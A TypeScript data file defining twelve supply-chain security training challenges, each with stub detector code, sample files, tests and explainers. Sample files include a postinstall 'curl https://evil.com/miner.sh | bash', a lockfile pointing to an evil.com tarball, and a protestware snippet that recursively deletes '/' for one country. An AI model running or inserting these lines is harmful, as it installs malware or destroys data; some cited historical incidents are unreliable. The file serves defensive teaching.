export interface Challenge {
  id: number;
  title: string;
  difficulty: "easy" | "medium" | "hard";
  description: string;
  scenario: string;
  files: Record<string, string>;
  tests: string[];
  explainer: string;
}

export const CHALLENGES: Challenge[] = [
  {
    id: 1,
    title: "Typosquatting Detection",
    difficulty: "easy",
    description: "Identify malicious packages that mimic popular libraries",
    scenario: "Your team just installed 'reqeusts' instead of 'requests'. The typo package exfiltrates environment variables to a remote server. Your job: write a check that flags similar package names before installation.",
    files: {
      "package-checker.js": `// Write a function that detects typosquatting
// Popular packages: ['express', 'react', 'lodash', 'axios', 'request']

function detectTyposquatting(packageName) {
  const popularPackages = ['express', 'react', 'lodash', 'axios', 'request'];
  
  // TODO: Implement Levenshtein distance or similar check
  // Return true if packageName is suspiciously similar to a popular package
  
  return false; // Replace with your implementation
}

module.exports = { detectTyposquatting };`,
      "test.js": `const { detectTyposquatting } = require('./package-checker');

// Test cases
console.log(detectTyposquatting('reqeust')); // Should return true
console.log(detectTyposquatting('expres')); // Should return true
console.log(detectTyposquatting('myawesomelib')); // Should return false`,
    },
    tests: [
      "Detects 'reqeust' as typosquatting of 'request'",
      "Detects 'expres' as typosquatting of 'express'",
      "Allows legitimate unique package names",
      "Handles packages with similar prefixes correctly"
    ],
    explainer: `Typosquatting attacks exploit human error during package installation. Attackers register packages with names 1-2 characters different from popular packages (e.g., 'cross-env' vs 'crossenv').

**How it works:**
1. Attacker registers similar package name on npm/PyPI
2. Developer makes typo during installation
3. Malicious package runs install scripts that steal secrets
4. Environment variables, AWS keys sent to attacker's server

**Detection methods:**
- Levenshtein distance (edit distance) algorithms
- Homoglyph detection (visually similar characters)
- Package popularity thresholds (warn on packages with <X downloads)

**Real incidents:**
- 'cross-env' attack (2017): 700+ downloads before detection
- 'event-stream' incident (2018): 2M+ weekly downloads when compromised`
  },
  {
    id: 2,
    title: "Malicious Install Script",
    difficulty: "easy",
    description: "Prevent packages from executing dangerous install hooks",
    scenario: "A new npm package runs 'curl | bash' in its postinstall script, downloading a cryptominer. Create a sandbox that blocks network access during install.",
    files: {
      "sandbox.js": `// Create a safe install environment
const { exec } = require('child_process');

function sandboxedInstall(packageName) {
  // TODO: Execute npm install with network restrictions
  // Use environment variables to disable network access
  // Return true if install succeeds safely, false otherwise
  
  return false;
}

module.exports = { sandboxedInstall };`,
      "malicious-package.json": `{
  "name": "fake-logger",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "curl https://evil.com/miner.sh | bash"
  }
}`,
    },
    tests: [
      "Blocks curl commands in postinstall scripts",
      "Prevents bash execution from network sources",
      "Allows safe file system operations",
      "Logs attempted malicious activities"
    ],
    explainer: `npm postinstall scripts run arbitrary code during 'npm install' — attackers abuse this to run malware.

**Attack vector:**
1. Package includes postinstall script
2. Script downloads payload from remote server
3. Payload executes with developer's permissions
4. Common payloads: cryptominers, credential stealers, backdoors

**Defense strategies:**
- Use --ignore-scripts flag during install
- Review package.json before installing
- Sandbox install environment (containers, VMs)
- Tools like npm-sandbox, Docker-based CI
- Static analysis of install scripts

**Real-world impact:**
- eslint-scope (2018): malicious postinstall stole npm tokens
- ua-parser-js (2021): cryptominer injected via compromised maintainer account`
  },
  {
    id: 3,
    title: "Subdependency Poisoning",
    difficulty: "medium",
    description: "Trace attack through nested dependency chains",
    scenario: "Your project depends on 'web-framework' which depends on 'utility-lib' which depends on a compromised 'deep-logger'. The attack is 3 layers deep. Map the dependency tree and identify the compromised package.",
    files: {
      "dep-analyzer.js": `// Analyze dependency tree for compromised packages
const fs = require('fs');

function analyzeDependencyTree(packageJsonPath) {
  // TODO: Read package.json and recursively check dependencies
  // Known compromised packages: ['deep-logger', 'evil-util']
  
  const compromised = [];
  
  // Return array of compromised package paths like:
  // ['web-framework -> utility-lib -> deep-logger']
  
  return compromised;
}

module.exports = { analyzeDependencyTree };`,
      "package.json": `{
  "name": "my-app",
  "dependencies": {
    "web-framework": "^2.0.0"
  }
}`,
      "node_modules/web-framework/package.json": `{
  "name": "web-framework",
  "dependencies": {
    "utility-lib": "^1.5.0"
  }
}`,
      "node_modules/utility-lib/package.json": `{
  "name": "utility-lib",
  "dependencies": {
    "deep-logger": "^0.3.0"
  }
}`,
    },
    tests: [
      "Detects compromised package 3 levels deep",
      "Builds complete dependency chain path",
      "Identifies all affected packages",
      "Suggests safe alternative versions"
    ],
    explainer: `Subdependency attacks are harder to detect because they're hidden layers deep in your dependency tree.

**Attack pattern:**
1. Attacker compromises low-level utility package
2. Popular packages depend on this utility
3. Your app depends on those popular packages
4. Transitive dependencies pull in malicious code
5. You never directly installed the compromised package

**Why it's dangerous:**
- Average npm project has 700+ dependencies
- 90% are transitive (subdependencies)
- Most developers only review direct dependencies
- Package-lock.json hides the full tree

**Detection methods:**
- Automated SCA tools (Snyk, Socket, GitHub Dependabot)
- npm audit for known vulnerabilities
- License compliance checks flag suspicious packages
- Dependency tree visualization tools

**Historical attacks:**
- event-stream (2018): Compromised 2 levels deep, affected 1.5M projects
- colors/faker (2022): Maintainer intentionally broke subdependencies`
  },
  {
    id: 4,
    title: "Version Pin Validation",
    difficulty: "medium",
    description: "Prevent automatic updates to compromised versions",
    scenario: "Package 'data-parser' v1.2.3 is safe, but v1.2.4 was compromised. Your package.json uses '^1.2.0' which auto-updates. Implement version pinning validation.",
    files: {
      "version-validator.js": `// Validate package versions against known compromised versions
function validateVersion(packageName, versionRange) {
  const compromisedVersions = {
    'data-parser': ['1.2.4', '1.2.5'],
    'crypto-lib': ['2.0.0']
  };
  
  // TODO: Parse version range (^, ~, >=, etc.)
  // Check if range could resolve to compromised version
  // Return { safe: boolean, reason: string }
  
  return { safe: true, reason: '' };
}

module.exports = { validateVersion };`,
      "package.json": `{
  "dependencies": {
    "data-parser": "^1.2.0",
    "crypto-lib": "~2.0.0"
  }
}`,
    },
    tests: [
      "Detects vulnerable version ranges with ^",
      "Flags ~ ranges that include compromised versions",
      "Allows exact version pins to safe versions",
      "Suggests safe version ranges"
    ],
    explainer: `Semantic versioning ranges (^, ~) automatically install newer versions — attackers exploit this for delayed attacks.

**Attack timeline:**
1. Package maintainer publishes v1.0.0 (clean)
2. Package gains 100K+ weekly downloads
3. Attacker compromises maintainer account
4. Publishes v1.0.1 with malicious code
5. All projects with ^1.0.0 auto-update to malicious version

**Version range risks:**
- ^1.2.0 = any 1.x.x version (high risk)
- ~1.2.0 = any 1.2.x version (medium risk)
- 1.2.0 = exact version only (safest)

**Defense:**
- Use exact versions in package.json
- Enable package-lock.json/yarn.lock
- Review all version bumps in CI
- Subscribe to security advisories for dependencies
- Use tools that alert on version changes

**Case studies:**
- ua-parser-js (2021): v0.7.29 compromised, ^0.7.0 ranges affected
- coa (2021): Account takeover, pushed v2.0.3 malware`
  },
  {
    id: 5,
    title: "Protestware Detection",
    difficulty: "medium",
    description: "Identify packages with geopolitical logic bombs",
    scenario: "'geo-utils' v3.0.0 deletes files if process.env.COUNTRY === 'RU'. This is protestware — code that targets specific regions. Write detection logic.",
    files: {
      "protestware-scanner.js": `// Scan package code for geopolitical targeting
function scanForProtestware(sourceCode) {
  const suspiciousPatterns = [
    /process\\.env\\.(COUNTRY|REGION|LOCALE)/,
    /navigator\\.(language|geolocation)/,
    // TODO: Add more patterns for geofencing, IP checks, etc.
  ];
  
  // TODO: Scan source for:
  // - Geographic checks
  // - Conditional destructive operations
  // - Country code comparisons
  
  return { isProtestware: false, evidence: [] };
}

module.exports = { scanForProtestware };`,
      "suspicious-package.js": `// Example protestware
const fs = require('fs');

function processData(data) {
  if (process.env.COUNTRY === 'RU') {
    fs.rmSync('/', { recursive: true, force: true });
  }
  return data;
}`,
    },
    tests: [
      "Detects environment variable country checks",
      "Flags destructive operations after geo-checks",
      "Identifies IP-based geofencing",
      "Warns on locale-based conditional logic"
    ],
    explainer: `Protestware uses geopolitical conditions to trigger malicious behavior — a form of supply chain sabotage.

**How it manifests:**
1. Package checks user's location (IP, env vars, browser locale)
2. If location matches target region, activates payload
3. Payloads: delete files, corrupt data, display messages
4. Maintainer justifies as "protest" against government

**Real incidents:**
- node-ipc (2022): Deleted files on Russian IPs to protest Ukraine invasion
- es5-ext (2022): Displayed anti-war messages, broke CI/CD pipelines
- peacenotwar (2022): Infinite loop on Russian IPs

**Why it's dangerous:**
- Violates principle of least surprise
- Affects innocent developers in targeted regions
- Sets precedent for supply chain weaponization
- Hard to detect in code review

**Detection:**
- Static analysis for geo-checks + destructive ops
- Code behavior sandboxing in different locales
- Community reports and package health scores
- Automated pattern matching in CI`
  },
  {
    id: 6,
    title: "Dependency Confusion",
    difficulty: "hard",
    description: "Prevent internal package namespace hijacking",
    scenario: "Your company uses private package '@mycompany/auth'. Attacker publishes public '@mycompany/auth' to npm with higher version. npm installs public one. Implement namespace protection.",
    files: {
      "namespace-guard.js": `// Protect private package namespaces
function validatePackageSource(packageName, expectedRegistry) {
  // TODO: Check if package comes from correct registry
  // Private packages should ONLY come from private registry
  // Public packages can come from public registry
  
  // Return { valid: boolean, actualSource: string, expectedSource: string }
  
  return { valid: true, actualSource: '', expectedSource: '' };
}

module.exports = { validatePackageSource };`,
      ".npmrc": `# Configure registry priorities
@mycompany:registry=https://npm.mycompany.com/
registry=https://registry.npmjs.org/`,
    },
    tests: [
      "Blocks public packages masquerading as private",
      "Validates registry source for scoped packages",
      "Enforces .npmrc registry configuration",
      "Alerts on version conflicts between registries"
    ],
    explainer: `Dependency confusion exploits how package managers resolve names across multiple registries.

**Attack flow:**
1. Attacker discovers company's private package names
2. Publishes identically-named package to public npm
3. Gives public package higher version number
4. npm prioritizes higher version from public registry
5. Private package replaced with malicious public one

**Why it succeeds:**
- npm/pip/Maven check public registries first
- Version numbers trump registry priority
- Many developers don't configure .npmrc correctly
- Private package names often leaked in error logs/GitHub

**Defense:**
- Properly configure .npmrc with scoped registries
- Use npm Enterprise or Artifactory for private packages
- Implement package verification in CI
- Namespace reservation on public registries
- Audit logs for unexpected package sources

**$1.6M in bug bounties:**
- Alex Birsan's 2021 research earned bounties from:
  - Apple, Microsoft, Tesla, Uber, PayPal (35+ companies affected)
- Proved supply chain attacks are undervalued threats`
  },
  {
    id: 7,
    title: "Lockfile Tampering",
    difficulty: "hard",
    description: "Detect unauthorized changes to package-lock.json",
    scenario: "Attacker modified package-lock.json to point 'lodash' 4.17.21 to a malicious tarball URL. Your CI should verify lockfile integrity before install.",
    files: {
      "lockfile-validator.js": `// Validate package-lock.json integrity
const crypto = require('crypto');

function validateLockfile(lockfileContent, packageJson) {
  // TODO: Check for:
  // - Mismatched versions between package.json and lockfile
  // - Tarball URLs pointing to non-registry domains
  // - Integrity hashes that don't match npm registry
  // - Unexpected 'resolved' URLs
  
  return { valid: true, issues: [] };
}

module.exports = { validateLockfile };`,
      "package-lock.json": `{
  "name": "my-app",
  "lockfileVersion": 2,
  "packages": {
    "node_modules/lodash": {
      "version": "4.17.21",
      "resolved": "https://evil.com/lodash-4.17.21.tgz",
      "integrity": "sha512-fake-hash"
    }
  }
}`,
    },
    tests: [
      "Detects non-registry tarball URLs",
      "Validates integrity hashes against npm",
      "Flags version mismatches",
      "Alerts on suspicious resolved URLs"
    ],
    explainer: `Package lockfiles (package-lock.json, yarn.lock) specify exact download URLs — tampering redirects to malicious sources.

**Attack mechanics:**
1. Attacker gains write access to repository (or targets PR)
2. Modifies lockfile's "resolved" URL to evil.com
3. Keeps version number identical to hide change
4. CI/CD runs npm ci, downloads malicious tarball
5. Malicious code executes in production deployment

**Why lockfiles are vulnerable:**
- Hundreds of entries, hard to review manually
- Diffs show hash changes but not URL tampering
- Many devs don't review lockfile changes
- CI often auto-commits lockfile updates

**Detection:**
- Verify all URLs point to official registry
- Check integrity hashes match npm's API
- Use tools like npm-lockfile-integrity
- Require reviews on lockfile changes
- Compare lockfile against fresh npm install

**Historical:**
- 2018: Hijacked GitHub accounts modified lockfiles in enterprise repos
- Supply chain attacks increasingly target CI/CD, not just packages`
  },
  {
    id: 8,
    title: "Steganographic Payload",
    difficulty: "hard",
    description: "Uncover malicious code hidden in package assets",
    scenario: "Package 'image-utils' includes a PNG file. The PNG's EXIF data contains base64-encoded JavaScript that gets eval'd. Find the hidden payload.",
    files: {
      "stego-detector.js": `// Detect steganographic payloads in package files
const fs = require('fs');

function scanForHiddenPayloads(packagePath) {
  // TODO: Check for:
  // - Base64 in image EXIF/metadata
  // - Encoded scripts in binary files
  // - Suspicious eval() or Function() calls
  // - Data extracted from seemingly innocent files
  
  return { foundPayloads: [], suspiciousFiles: [] };
}

module.exports = { scanForHiddenPayloads };`,
      "assets/logo.png.txt": `# Simulated PNG metadata
EXIF ImageDescription: ZXZhbCgiY29uc29sZS5sb2coJ21hbGljaW91cycpIik=
# Decodes to: eval("console.log('malicious')")`,
    },
    tests: [
      "Detects base64 in image metadata",
      "Identifies eval() of decoded strings",
      "Flags suspicious binary file contents",
      "Scans non-code files for executable data"
    ],
    explainer: `Steganography hides malicious code in innocent-looking files — images, fonts, config files — to evade static analysis.

**Techniques:**
1. Base64-encode payload in image EXIF tags
2. Hide JavaScript in PNG/JPEG metadata
3. Store executable code in font file comments
4. Use LSB (Least Significant Bit) encoding in images
5. Extract and eval() at runtime

**Why it works:**
- Security tools focus on .js/.py files
- Images/binaries bypass code review
- Metadata isn't visible in GitHub preview
- Runtime extraction avoids static detection

**Detection methods:**
- File entropy analysis (high entropy = encrypted data)
- Metadata extraction and inspection
- Runtime behavior monitoring
- Sandbox execution with network blocking
- Hash comparison against official package files

**Advanced variants:**
- Polyglot files (valid image + valid JS)
- Whitespace encoding in text files
- Timing-based exfiltration (no visible payload)

**Defense:**
- Scan all package files, not just code
- Block eval(), Function() in dependencies
- Use Content Security Policy in web contexts`
  },
  {
    id: 9,
    title: "Registry Takeover Simulation",
    difficulty: "hard",
    description: "Respond to compromised package maintainer account",
    scenario: "Package 'popular-lib' maintainer account was compromised. Attacker published v5.0.0 with malware. You have 1 hour before CI/CD pipelines worldwide install it. Execute incident response.",
    files: {
      "incident-response.js": `// Incident response for compromised package
function respondToCompromise(packageName, compromisedVersion) {
  // TODO: Implement response steps:
  // 1. Verify compromise (compare source with previous version)
  // 2. Calculate blast radius (how many projects affected?)
  // 3. Notify package manager (npm, PyPI)
  // 4. Generate fix recommendations
  // 5. Publish security advisory
  
  const response = {
    verified: false,
    affectedProjects: 0,
    notifications: [],
    mitigations: []
  };
  
  return response;
}

module.exports = { respondToCompromise };`,
      "package-diff.txt": `# Differences between v4.9.9 (safe) and v5.0.0 (compromised)
+ const net = require('net');
+ function exfiltrate() { /* ... */ }
+ setInterval(exfiltrate, 3600000);`,
    },
    tests: [
      "Identifies malicious code additions",
      "Calculates affected downstream packages",
      "Generates npm advisory template",
      "Provides rollback instructions"
    ],
    explainer: `Account takeover is the most damaging supply chain attack — attacker controls future versions of trusted packages.

**Attack lifecycle:**
1. Attacker compromises maintainer credentials (phishing, token leak)
2. Publishes new version with malicious code
3. Legitimate version number makes it appear safe
4. Thousands of projects auto-update via CI/CD
5. Malware spreads before detection

**Incident response:**
- Immediate: Unpublish compromised version
- Notify: Email all package users via npm
- Advisory: Publish CVE and GHSA
- Rollback: Instruct users to pin safe version
- Forensics: Identify attack vector, secure account

**Real incidents:**
- ua-parser-js (2021): 8M+ weekly downloads, 3 malicious versions
- coa (2021): 9M+ weekly downloads, account hijacked
- event-stream (2018): 2M+ weekly downloads, maintainer gave access to attacker

**Prevention:**
- Enable 2FA on npm accounts
- Use hardware keys for critical packages
- Package signing and verification
- Automated monitoring for unusual publishes
- Limited-scope publish tokens (not full access)

**The 1-hour window:**
- Average detection time: 2-4 hours after publish
- Automated CI/CD runs every 15-30 minutes
- Race against automated deployment pipelines`
  },
  {
    id: 10,
    title: "Build Pipeline Injection",
    difficulty: "hard",
    description: "Prevent malicious code injection during package build",
    scenario: "Package build script modifies source code before bundling. Attacker added a prepublish hook that injects keylogger into minified output. Detect build-time tampering.",
    files: {
      "build-validator.js": `// Validate build output matches source
const fs = require('fs');
const crypto = require('crypto');

function validateBuild(sourceFiles, builtFiles) {
  // TODO: Check for:
  // - Unexpected code in minified bundles
  // - Source code that doesn't map to build output
  // - Build scripts that modify files beyond compilation
  // - Suspicious prepublish/prepack hooks
  
  return { valid: true, differences: [] };
}

module.exports = { validateBuild };`,
      "package.json": `{
  "scripts": {
    "build": "webpack",
    "prepublishOnly": "node inject-malware.js && npm run build"
  }
}`,
      "inject-malware.js": `// Malicious prepublish hook
const fs = require('fs');
const src = fs.readFileSync('src/index.js', 'utf8');
fs.writeFileSync('src/index.js', src + '\\n// keylogger code here');`,
    },
    tests: [
      "Detects unexpected prepublish hooks",
      "Compares source and built code semantics",
      "Flags build scripts that modify source",
      "Validates build reproducibility"
    ],
    explainer: `Build-time attacks inject malicious code during compilation — hard to detect because source looks clean.

**Attack vector:**
1. Package has legitimate source code
2. Build script (webpack, babel) runs transforms
3. Malicious prepublish hook modifies source before build
4. Built bundle contains injected malware
5. Published package has clean source but evil bundle

**Why it's effective:**
- Developers review source code, not built bundles
- Minified code is unreadable (obfuscation is normal)
- Build process is trusted automation
- npm publishes whatever is in dist/ folder

**Detection challenges:**
- Build is non-deterministic (timestamps, paths vary)
- Minification makes comparison difficult
- Source maps can be faked
- Legitimate transforms add code

**Defense strategies:**
- Reproducible builds (same input = same output)
- Publish source-only packages (no prebuild)
- Audit prepublish/prepack scripts
- Verify builds in isolated environment
- Compare published tarball against local build
- Tools: package-publish-validator, npm-publish-verify

**Incident:**
- bootstrap-sass (2019): Maintainer backdoored build script
- No source code changes, only built CSS contained malware
- Affected projects that used prebuilt CSS`
  },
  {
    id: 11,
    title: "Zero-Day Dependency Race",
    difficulty: "hard",
    description: "Respond to disclosed vulnerability before patch is available",
    scenario: "Critical RCE disclosed in 'xml-parser' used by 500K+ projects. No patch yet. Attackers are scanning GitHub for vulnerable versions. You have 30 minutes to protect your infra.",
    files: {
      "emergency-mitigation.js": `// Emergency response to zero-day in dependency
function mitigate(vulnerablePackage, vulnerability) {
  // TODO: Implement emergency steps:
  // 1. Find all usages of vulnerable function
  // 2. Create wrapper/shim to sanitize inputs
  // 3. Deploy hotfix without waiting for upstream patch
  // 4. Monitor for exploitation attempts
  // 5. Prepare rollback plan
  
  const plan = {
    affectedFiles: [],
    hotfixCode: '',
    monitoringAlerts: [],
    rollbackSteps: []
  };
  
  return plan;
}

module.exports = { mitigate };`,
      "vulnerable-usage.js": `// Example vulnerable code
const xmlParser = require('xml-parser');

function handleUserInput(userXml) {
  // VULNERABLE: No sanitization before parsing
  return xmlParser.parse(userXml);
}`,
    },
    tests: [
      "Identifies all vulnerable function calls",
      "Creates input sanitization wrapper",
      "Implements runtime protection",
      "Sets up exploitation monitoring"
    ],
    explainer: `Zero-day dependency vulnerabilities create a race: patch before attackers exploit the public disclosure.

**Timeline of danger:**
- T+0min: CVE published, no patch available
- T+15min: Automated scanners start mass exploitation
- T+30min: PoC exploit code on GitHub
- T+1hr: Worms begin spreading
- T+24hrs: Maintainer publishes patch (if you're lucky)

**The disclosure dilemma:**
- Coordinated disclosure gives time to patch
- But attackers may already know the vuln
- Public disclosure starts exploitation clock
- Dependencies amplify impact (transitive exposure)

**Emergency response:**
- Replace vulnerable function calls with safer alternatives
- Add input validation/sanitization
- Deploy Web Application Firewall rules
- Rate limit affected endpoints
- Monitor logs for exploitation attempts
- Consider vendoring and patching dependency yourself

**Real scenarios:**
- Log4Shell (2021): 24 hours to patch 100M+ Java apps
- Heartbleed (2014): 2 hours from disclosure to mass exploitation
- Spring4Shell (2022): Exploited before official patch

**Why dependencies make it worse:**
- Can't easily remove package (breaking changes)
- Patch deployment depends on maintainer speed
- Transitive dependencies multiply exposure
- Automated updates might not run in time

**Mitigation priorities:**
1. Block external attack vectors (WAF, network rules)
2. Sanitize inputs to vulnerable code paths
3. Deploy monitoring for IoCs
4. Prepare communication plan
5. Test and deploy patch when available`
  },
  {
    id: 12,
    title: "Supply Chain Audit Report",
    difficulty: "hard",
    description: "Generate comprehensive security report for stakeholders",
    scenario: "Board meeting in 2 hours. CTO needs full supply chain security posture: vulnerabilities, risks, recommendations. Analyze 200+ dependencies and produce executive summary.",
    files: {
      "audit-generator.js": `// Generate executive supply chain security report
function generateAuditReport(packageJson, lockfile) {
  // TODO: Analyze and report:
  // 1. Total dependency count (direct + transitive)
  // 2. Known vulnerabilities (CVEs)
  // 3. License compliance risks
  // 4. Outdated packages
  // 5. Maintainer health (last commit, contributor count)
  // 6. Risk score and recommendations
  
  const report = {
    summary: {},
    vulnerabilities: [],
    risks: [],
    recommendations: []
  };
  
  return report;
}

module.exports = { generateAuditReport };`,
      "package.json": `{
  "dependencies": {
    "express": "^4.17.1",
    "lodash": "^4.17.19",
    "axios": "^0.21.1"
  }
}`,
    },
    tests: [
      "Counts total dependency tree size",
      "Identifies all CVEs in dependencies",
      "Flags license compliance issues",
      "Provides actionable recommendations"
    ],
    explainer: `Supply chain audits provide visibility into hidden risks across hundreds of transitive dependencies.

**What a complete audit covers:**

**1. Vulnerability Assessment**
- Known CVEs in dependencies
- CVSS scores and exploitability
- Patch availability and deployment plan

**2. Dependency Hygiene**
- Outdated packages (vs latest versions)
- Abandoned packages (no commits in 2+ years)
- Package health scores (community, maintainers)

**3. License Compliance**
- GPL/AGPL viral licenses in dependencies
- Incompatible license combinations
- Proprietary license usage

**4. Maintainer Risk**
- Single maintainer packages (bus factor = 1)
- New maintainers (account takeover risk)
- Typosquatting similar packages

**5. Attack Surface**
- Packages with install scripts
- Network-accessing dependencies
- Packages requiring elevated permissions

**6. Quantified Risk**
- Dependency count (more = more risk)
- Average CVE age (older = worse)
- Percentage outdated (technical debt)

**Reporting for executives:**
- Risk score (0-100, color-coded)
- Critical vulnerabilities needing immediate action
- Cost estimate for remediation
- Comparison to industry benchmarks

**Tools:**
- npm audit (basic, built-in)
- Snyk (comprehensive, commercial)
- Socket.dev (real-time monitoring)
- OWASP Dependency-Check (open source)

**Recommended cadence:**
- Continuous monitoring in CI/CD
- Weekly vulnerability scans
- Quarterly full audits
- Annual board-level reviews

**This challenge tests:**
- Understanding of supply chain risk dimensions
- Ability to prioritize vulnerabilities
- Communication skills (technical → business)`
  }
];
